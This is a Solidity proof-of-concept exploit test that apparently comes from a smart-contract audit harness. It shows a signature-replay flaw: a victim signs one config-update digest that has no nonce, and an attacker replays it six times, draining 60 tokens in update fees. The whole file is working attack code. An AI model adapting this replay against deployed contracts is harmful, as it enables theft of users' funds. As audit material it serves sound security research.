// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L04_r4 is ExhibitHarness {
    address constant FEE = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // admin setup
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        uint256 victimPk = 0xA11CE;
        address victim = vm.addr(victimPk);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(FEE);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // victim creates a paid agent; worker picks it up
        bytes32 pid = keccak256("l04-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";
        vm.prank(victim);
        bytes32 requestID =
            blueprint.createAgentWithToken(pid, proposal, workerAddress, url, address(mockToken));
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        // victim signs ONE config update intent (no nonce in digest)
        string memory cfg = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 before = mockToken.balanceOf(victim);

        // attacker relays the signature once (legitimate), then replays it 5 times
        for (uint256 i = 0; i < 6; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);
        }

        uint256 afterBal = mockToken.balanceOf(victim);
        // 6 x 10e18 update fees drained from victim via signature replay
        assertEq(before - afterBal, 60e18, "replay did not drain victim funds");
    }
}
